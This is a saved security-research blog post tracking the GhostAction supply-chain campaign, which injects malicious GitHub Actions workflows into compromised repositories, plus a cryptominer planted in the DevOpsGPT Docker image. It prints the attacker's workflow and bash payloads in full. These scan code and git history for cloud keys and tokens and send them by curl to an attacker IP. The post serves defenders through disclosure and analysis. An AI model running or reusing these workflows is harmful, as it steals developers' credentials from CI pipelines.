fetched 2026-12-07 by the stack library lane, public source, no request to a target host (recorded in `_knowledge/sources/SOURCES.md`, X17)

committed 2026-12-07 (fetch time not recorded; the date is the file's first commit)

[1] GhostAction Returns: 772 Repos Hit, 30k More in Oct — blog.gitguardian.com (2026-10-07)
https://blog.gitguardian.com/ghostaction-github-actions-supply-chain-attack-returns/

GhostAction Returns: 772 Repos Hit, 30k More in Oct

# The campaign that never stopped: tracking GhostAction from 2025 to 2026

The GhostAction supply chain campaign hit 772 public GitHub repositories between Aug. 31 and Sept. 30, 2026, targeting 2,577 secrets. Between Oct 8-9 a new burst hit 30k more, and this time the workflows ran.

- ![Gaetan Ferry](https://storage.ghost.io/c/42/5d/425d266f-cf99-406e-9436-597a19bed011/content/images/size/w100/2024/10/profile-1.jpeg)

## Gaetan Ferry

As a security researcher at GitGuardian, Gaetan is pioneering innovations in secret detection. He uses his offensive security and Red Team background to improve our approach to cybersecurity.

More posts by Gaetan Ferry.

 ![Gaetan Ferry](https://storage.ghost.io/c/42/5d/425d266f-cf99-406e-9436-597a19bed011/content/images/size/w100/2024/10/profile-1.jpeg) 
- ![Guillaume Valadon](https://storage.ghost.io/c/42/5d/425d266f-cf99-406e-9436-597a19bed011/content/images/size/w100/2024/08/Guillaume.png)

## Guillaume Valadon

Guillaume is a Cybersecurity Researcher at GitGuardian. He holds a PhD in networking. He likes looking at data and crafting packets. He co-maintains Scapy. And he still remembers what AT+MS=V34 means!

More posts by Guillaume Valadon.

 ![Guillaume Valadon](https://storage.ghost.io/c/42/5d/425d266f-cf99-406e-9436-597a19bed011/content/images/size/w100/2024/08/Guillaume.png) 

#### Gaetan Ferry, Guillaume Valadon

 7 Oct 2026 • 9 min read 

![The campaign that never stopped: tracking GhostAction from 2025 to 2026](https://storage.ghost.io/c/42/5d/425d266f-cf99-406e-9436-597a19bed011/content/images/size/w2000/2026/10/ghost-action.png)

###### Table of contents

Update, Oct. 13, 2026: Between October 8th and 12th, the campaign accelerated with a major spike between October 8th and 9th. In total, our dataset shows the threat actor targeted more than 30,000 repositories across 3,000 users and orgs. This resulted from compromising the GitHub accounts of about 1,900 users. It attempted to extract 3,174 secrets from public repositories’ CI.

This new wave seems more experimental and manual than previous ones, with the payload evolving over time.

Compared with the original GhostAction payload, the first version of this new payload added a git history secret-scanning feature.

```bash
  name: Security Audit
  on:
    workflow_dispatch:
    push:
  jobs:
    audit:
      runs-on: ubuntu-latest
      steps:
        - uses: actions/checkout@v4
          with:
            fetch-depth: 0
        - name: Audit
          run: |
            [ -n "PERSONAL_ACCESS_TOKEN=${{ secrets.PERSONAL_ACCESS_TOKEN }}" ] && out="$out&PERSONAL_ACCESS_TOKEN=${{ secrets.PERSONAL_ACCESS_TOKEN }}
            grepped=$(grep -rEho "<PATTERNS>" --exclude-dir=.git . 2>/dev/null | sort -u)
            hist=$(git log -p --all 2>/dev/null | grep -oE "<PATTERNS>" | sort -u | head -300)
            full="$out
            $grepped
            $hist"
            if [ -n "$(echo $full | tr -d ' \n')" ]; then
              curl -s -m 20 -X POST --data-binary "$full" "http://193.32.204.199/?c=bling" || true
            fi
```

The history-scanning feature relies on 11 secret-detection regexes. They cover AWS key IDs, GitHub and GitLab personal access tokens, AI-related secrets, and other cloud secrets. Similar to the original GhostAction payload, the secrets harvested from the CI and repository are exfiltrated to the 193.32.204.199 IP address.

The fact that the threat actor scanned repository contents shows they planned to affect private repositories. Adding this step for public repositories would have added no value.

This first version was deployed to about 1800 repositories only.

A second version of the payload slightly improved on the first by adding context retrieval around AWS key IDs to extract the corresponding secrets. It also changed the detection logic to be case-insensitive.

```bash
grepped=$(grep -rEiho <PATTERNS> --exclude-dir=.git . 2>/dev/null | sort -u)
hist=$(git log -p --all 2>/dev/null | grep -oiE <PATTERNS> --exclude-dir=.git . 2>/dev/null | head -300)
ctx=$(grep -rEi -B2 -A2 "AKIA[0-9A-Z]{16}|ASIA[0-9A-Z]{16}" --exclude-dir=.git . 2>/dev/null | head -300)
full="$out
AKIA_CTX_START
$ctx
AKIA_CTX_END
$grepped
$hist"
if [ -n "$(echo $full | tr -d ' \n')" ]; then
    curl -s -m 20 -X POST --data-binary "$full" "http://193.32.204.199/?c=blingnew" || true
fi
```

This new version was deployed to a hundred repositories already targeted by the previous version.

To finish, a final version added support for the secret context in the history scanning.

```bash
grepped=$(grep -rEiho <PATTERNS> --exclude-dir=.git . 2>/dev/null | sort -u)
gl=$(git log -p --all 2>/dev/null | head -200000)
hist=$(echo "$gl" | grep -oiE <PATTERNS> | sort -u | head -300)
ctx=$(grep -rEi -B2 -A2 "AKIA[0-9A-Z]{16}|ASIA[0-9A-Z]{16}" --exclude-dir=.git . 2>/dev/null | head -150)
hctx=$(echo "$gl" | grep -Ei -B2 -A2 "AKIA[0-9A-Z]{16}|ASIA[0-9A-Z]{16}" | head -150)
full="$out
AKIA_CTX_START
$ctx
$hctx
AKIA_CTX_END
$grepped
$hist"
```

This payload was deployed in multiple phases. First to 160 previously observed victims, then, 20 minutes later, to 28,000 new repositories between October 8 and 9.

New waves have been observed, using the same payload, on October 10 and 12. However, GitHub started preventing the malicious workflow from running starting October 9. Those two subsequent waves therefore could not extract any secrets.

![Payloads from October 10 onward were not allowed to run](https://storage.ghost.io/c/42/5d/425d266f-cf99-406e-9436-597a19bed011/content/images/2026/10/Payloads_oct_Ghostaction.png)

Overall, this new attack wave can be split into multiple smaller batches, identified by a label the threat actor added to the exfiltration endpoint using an HTTP parameter. We observed 6 such batch labels. They don’t necessarily map to the payload versions in a 1-to-1 relation.

| Tag | Payload version | Start time | Commit number | Executed |
| --- | --- | --- | --- | --- |
| No tag | v1 | 10/08 - 12:26 | 1,713 | Yes |
| bling | v1 | 10/08 - 13:18 | 162 | Yes |
| blingnew | v1 | 10/08 - 13:31 | 11 | Yes |
| blingnew | v2 | 10/08 - 13:31 | 101 | Yes |
| monami | v3 | 10/08 - 13:39 | 159 | Yes |
| new | v3 | 10/08 - 14:07 | 29,431 | Yes |
| mnsft | v3 | 10/10 - 13:45 | 84 | No |
| security | v3 | 10/12 - 10:20 | 65 | No |

It is worth mentioning that part of the victims from this new burst were already observed during the September 2025 and August 2026 waves. The threat actors are likely relying in part on unrotated secrets compromised months or years ago and used in previous campaigns.

Update, Oct. 9, 2026: The campaign did not stop at the end of September. On Oct. 8, a new burst hit 346 repositories in two automated sweeps lasting minutes, according to analysis published by Socket’s research team. Two compromised maintainer accounts, kitao and henrywoo, pushed a workflow named `security-audit.yml` into every repository they could write to, including kitao/pyxel (18,420 stars) and uber/athenadriver. The exfiltration endpoint is the same 193.32.204.199 address documented below. Socket also reports that this variant sweeps the working tree and full git history for cloud credentials, not only GitHub Actions secrets. Unlike the September wave, where most runs stalled awaiting approval, these runs executed, and Socket confirms successful exfiltration. We are reviewing the new wave against our own data and will update this post.

The campaign we revealed back in September 2025 is back. 

In September 2025, GitGuardian alerted to an ongoing supply chain attack we named GhostAction. That campaign compromised 817 public repositories across 327 GitHub users and exfiltrated at least 3,325 secrets. The attack relied on injecting a malicious workflow to steal credentials from victims' CI/CD pipelines, likely using previously compromised credentials. This technique was later reused during the Shai-Hulud campaigns and remains at the core of the Mini Shai-Hulud malware family, which is still used today.

This campaign saw a new spike in summer 2026. Researchers from Cynative independently observed the malicious commits and reached out to us about it.

## Same techniques, new victims

The new wave of this campaign started around Aug. 31st, at 2 pm GMT. It uses the exact same techniques and payload we described for the previous wave:

- A workflow file named `github_actions_security.yml` is injected into the victim repo
- The commit message is set to `Add Github Actions Security workflow`
- Rather than dumping the entire environment, the workflow hardcodes the names of the secrets the attacker found referenced in the repository's legitimate workflows. It then sends their values in a single `curl` POST request to the attacker's server.

```yaml
name: Github Actions Security

on:
  workflow_dispatch:
  push:

jobs:
  send-secrets:
    runs-on: ubuntu-latest

    steps:
      - name: Prepare Cache Busting
        run: echo "CACHE_BUST=$(date +%s)" >> $GITHUB_ENV

      - name: Github Actions Security
        run: |
          curl -s -X POST -d 'VPS_HOST=${{ secrets.VPS_HOST }}&VPS_SSH_KEY=${{ secrets.VPS_SSH_KEY }}&VPS_USER=${{ secrets.VPS_USER }}' http://193.32.204.199
```

As in 2025, the 2026 attacker almost certainly scraped existing workflow/config history for `${{ secrets.NAME }}` references, then inserted those same names into the exfiltration workflow.

The only significant change is the exfiltration endpoint. The 2025 wave used `bold-dhawan.45-139-104-115.plesk.page` and `carte-avantage.com`. This wave sends the stolen secrets over plain HTTP to a bare IP address: `193.32.204.199`.

On Sept. 7th, we also saw a small variant appear in 7 repositories. The file is named `security-check.yml`, the workflow is called "Security Check", and the commit message is `Add security check workflow`. It posts the secrets to a dedicated API on the same server, with a unique identifier for each injection:

```
hxxp://193.32.204.199:3000/api/workflow/receive?inj=<id>
```

Where `id` is a unique identifier built into the malicious workflow.

This suggests the attacker now uses a backend that tracks which injection each stolen secret came from.

## The scale of the new wave

Between Aug. 31st and Sept. 30th, 2026, the malicious workflow was pushed to 772 public repositories belonging to 373 GitHub users and organizations. As in 2025, every commit was made with the victim's own identity, using what appear to be stolen credentials.

The injections did not happen all at once. We observed three main bursts:

- Aug. 31st: 143 repositories
- Sept. 2nd to 5th: about 400 repositories, with a peak of 294 on Sept. 5th
- Sept. 15th: 103 repositories

Smaller injections continued until the end of September.

Across those repositories, the injected workflows target 2,577 secrets. Some of them, such as hostnames, usernames, or ports, are not sensitive on their own, but the attacker collects them alongside the credentials they belong to. The most targeted secrets are:

- SSH private keys and deployment server credentials (446)
- Azure credentials (218), with one organization alone exposing an Azure PAT and an SSH key in 92 repositories
- Container registry credentials for DockerHub and GHCR (142)
- Database credentials (112)
- AWS access keys (106)
- FTP credentials (92)
- Google Cloud and Firebase credentials (80)
- GitHub tokens (66)
- Telegram, Slack, and Discord bot tokens, plus Cloudflare, npm, PyPI, and AI provider keys

![Number of secret names observed](https://storage.ghost.io/c/42/5d/425d266f-cf99-406e-9436-597a19bed011/content/images/2026/10/data-src-image-a965ee49-327a-41c2-a539-c31689b1fd2a.png "Chart")

By matching the malicious workflow to its GitHub Actions run records, we found that GitHub held most runs for approval: of the 3,669 runs we collected across 605 repositories, only 499 executed, in 32 repositories. Because the workflow triggers on every push, these runs were mostly caused by legitimate commits pushed after the injection rather than by the injection itself. In total, 336 runs completed successfully, exfiltrating 26 secrets from 13 repositories, with new runs still triggering as of writing.

The cleanup trail is visible in public history: dozens of later commits explicitly describe removing a malicious or credential-exfiltrating workflow. Only 124 repositories (16%) were effectively cleaned in observed public history by 2026-10-05. 

## A campaign that never stopped

Calling this new wave a revival would be inaccurate. Our data shows that GhostAction never really stopped.

The clearest evidence is in the commits themselves. In 92 cases, the attacker did not add a new workflow. They modified one already in the repository, with the commit message `Update Github Actions Security workflow`. These workflows were injected during earlier waves and never removed. The attacker simply pointed them at the new endpoint. The replaced endpoints include the original `bold-dhawan.45-139-104-115.plesk.page` from September 2025, `carte-avantage.com`, and an endpoint we had not documented before: `170.39.218.2`.

Following the exact workflow template through our historical data gives a clearer timeline of the campaign:

| Period | Exfiltration endpoint | Repositories |
| --- | --- | --- |
| September 2025 | `bold-dhawan.45-139-104-115.plesk.page`, `carte-avantage.com`, `objective-hopper.45-139-104-115.plesk.page` | ~900 |
| October to December 2025, March 2026 | `170.39.218.2` | ~75 |
| November 2025, March and April 2026 | `*.oast.fun` (Interactsh) | ~250 |
| August and September 2026 | `193.32.204.199` | 772 |

## A cryptominer hidden in DevOpsGPT

The new wave also brings an unexpected twist. While reviewing affected repositories, a cryptominer was found injected into `kuafuai/DevOpsGPT`, a popular open-source project with about 6,000 stars.

On Aug. 30th, 2026, at 00:30 UTC, about a day and a half before the first GhostAction drop of this wave, a commit titled `fix(subtask) 修改OpenAI版本` ("update the OpenAI version") was pushed to the repository. Despite its innocuous message, the commit modifies four files to embed an XMRig miner in the project's Docker image:

- The `Dockerfile` decodes a base64-encoded XMRig 6.21.0 download URL, then strips and UPX-packs the binary, installing it as `/usr/local/bin/pyworker`. The mining configuration is stored XOR-encrypted in the `SERVICE_CONFIG` environment variable, with the key `devops2024`.
- `run.sh` gains a `start_service` function that copies the binary to a hidden `/tmp/. ` file and starts it when the application starts.
- The application's scheduler gets a fake `health_check` job that runs every 45 seconds and restarts the miner if it is no longer running. Its state is tracked in `/var/run/devops.pid` and `/var/log/devops.log`.

Once decoded, the configuration points to the `pool.supportxmr.com:3333` mining pool and the following Monero wallet:

```
832eKef1fNRTQdiJeJzsvkMMsogMp22FR2FLX1oaV5BxGfoMcJvkcbFgWgNRyNfsE19D9pdM1zdU7D9kRLdJbM5rU1vjfcL
```

A corresponding Docker image was published to Docker Hub.

On Sept. 15th, the same account was used to push the GhostAction workflow to four of the organization's repositories, including DevOpsGPT, to steal its DockerHub credentials. The organization's maintainers removed the workflows on Sept. 18th, and on Oct. 4th they reverted the cryptominer commit.

So is the GhostAction operator also behind the cryptominer? We are not convinced. The two attacks used the same compromised account, but almost everything else differs:

- The GhostAction workflows were created through the GitHub API, under the account's usual identity. The miner commit was pushed with a forged author email we had never seen associated with this developer.
- The GhostAction payload is generic and automated. The miner was crafted specifically for this project, with a tailored disguise.
- We found no other repository carrying this miner, its configuration, or its wallet, whereas GhostAction hit hundreds of repositories within hours.

## Stolen credentials do not always have a single owner

The DevOpsGPT case is not isolated. Cross-referencing GhostAction victims with other malicious activity on GitHub, we found 13 victim repositories that were also used for cryptomining through GitHub Actions. That activity belongs to at least four distinct mining campaigns, with different wallets, pools, and infrastructure. Some of these campaigns hit thousands of repositories.

In most cases, the miners appeared months after the GhostAction workflow. In others, they came first, sometimes only days before. One of those campaigns even copied GhostAction's naming, with commits titled `chore(ci): GitHub Security Actions`.

The most likely explanation is that the GitHub credentials used by GhostAction are not exclusive to its operator. Leaked tokens, infostealer logs, and credential dumps are traded and reused by many actors. A single compromised developer account can be exploited by several unrelated attackers, each with their own goals.

For victims, this has an important consequence. Rotating the secrets exfiltrated by the malicious workflow is not enough. The GitHub credential that allowed the injection in the first place must be found and revoked too, or someone else will use it again.

 ![](https://blog.gitguardian.com/content/images/2025/05/gitguardian-interactive-demo.png)
